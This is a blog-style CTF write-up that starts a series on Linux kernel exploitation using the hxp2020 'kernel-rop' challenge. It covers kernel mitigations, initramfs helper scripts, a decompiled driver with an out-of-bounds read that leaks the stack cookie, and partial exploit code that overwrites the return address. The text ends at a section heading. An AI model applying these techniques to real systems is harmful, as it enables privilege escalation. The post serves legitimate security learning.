# Learning Linux kernel exploitation - Part 1 - Laying the groundwork

**Disclaimer**: This post will cover basic steps to accomplish a privilege escalation based on a vulnerable driver. The basis for this introduction will be a challenge from the [hxp2020 CTF](https://2020.ctf.link/?ref=0x434b.dev) called "kernel-rop". There's (obviously) write-ups for this floating around the net (check references) already and as it turns out this exact challenge has been taken apart in depth by (ChrisTheCoolHut and @_lkmidas), for part two I'll prepare a less prominent challenge or ignore those CTF challenges completely... So, this here very likely won't include a ton of novelty compared to what's out there already. However, that's not the intention behind this post. It's just a way for me to persist the things I learned during research and along the way to solving this one. Another reason for this particular CTF challenge is its simplicity while also being built around a fairly recent kernel. A perfect training environment :)!

With that out of the way, let's get right into it. The primary goal for kernel pwning is unlike for user land exploitation to not directly spawn a shell but abuse the fact that we're having control of vulnerable kernel code that we hope to abuse to elevate privileges in a system. Spawning a shell only comes after, at least in your typical CTF-style scenarios. Sometimes having an arbitrary read-write primitive may already be enough to exfiltrate sensitive information or overwrite security critical sections.

## Init

The situation we're presented with is straightforward:

![](https://0x434b.dev/content/images/2022/02/image-90.png)

Initial setup as intended by the authors of the challenge

The environment to be exploited has a full set of mitigations enabled:

1.  Kernel ASLR - Similar to user land ASLR
2.  SMEP/SMAP - Marks all userland pages as non RWX when execution happens in kernel land
3.  KPTI - Separates user land and kernel land page tables all together (There are a few more details here that I omitted for brevity, check [here](https://0x434b.dev/what-the-buzz/) for more info).

Luckily, the environment is fully under our control, so for testing purposes we can toggle the mitigations to make our life a tad easier for the exploit development process :)! Furthermore, we can see that the provided file system `initramfs.cpio.gz` is supplied in a compressed manner, so when we want to include our exploit we would need to unpack the file system, place our payload and pack it again. This is tedious, even more so in development cycles of an exploit. Having convenient scripts for these steps helps a lot.

``` bash
#!/bin/bash

# Decompress a .cpio.gz packed file system
mkdir initramfs
pushd . && pushd initramfs
cp ../initramfs.cpio.gz .
gzip -dc initramfs.cpio.gz | cpio -idm &>/dev/null && rm initramfs.cpio.gz
popd
```

``` bash
#!/bin/bash

# Compress initramfs with the included statically linked exploit
in=$1
out=$(echo $in | awk '{ print substr( $0, 1, length($0)-2 ) }')
gcc $in -static -o $out || exit 255
mv $out initramfs
pushd . && pushd initramfs
find . -print0 | cpio --null --format=newc -o 2>/dev/null | gzip -9 > ../initramfs.cpio.gz
popd
```

I found the disassembly here to be a tad confusing at first, at least in terms of how the `__memcpy` has been set up. Hence, I rewrote the disassembly into better readable C. Essentially, what is happening here is the following:

``` c
int hackme_buf[0x1000];

// 1
size_t hackme_read(file *f, char *data, size_t size, size_t *off) {
	// __fentry__ stuff omitted, as it's ftrace related
    int tmp[32];
    // 2 OOB-R
    void *res = memcpy(hackme_buf, tmp, size);
    // Useless check against OOB-R
    if (size > 0x1000) {
    	printk(KERN_WARNING "Buffer overflow detected (%d < %lu)!\n", 4096LL, len);
        BUG();
    }
    // 3 Some sanity checks before writing the whole buffer ...
    // that is user controlled in size back to userland.
    // This is a leak!
    __check_object_size(hackme_buf, size, data);
    unsigned long written = copy_to_user(data, hackme_buf, size);
   	if(written) {
    	return size;
    }
    return -1;
}
```

Hand decompiled C code of hackme_read

``` c
void open_dev() {
	// As before
};

void leak_cookie() {
	// As before
}

void write_ret() {
    uint8_t sz = 50;
    uint64_t payload[sz];
    payload[cookie_off++] = cookie;
    payload[cookie_off++] = 0x0;
    payload[cookie_off++] = 0x0;
    payload[cookie_off++] = 0x0;
    payload[cookie_off++] = 0x4141414141414141;  // return address

    uint64_t data = write(global_fd, payload, sizeof(payload));

    puts("[!] If you can read this we failed the mission :(");
}

int main(int argc, char** argv) {
    open_dev();
    leak_cookie();
    write_ret();
}
```

code to take control over rip

![](https://0x434b.dev/content/images/2022/02/image-99.png)

#### Version 1: Trampoline goes "weeeh"
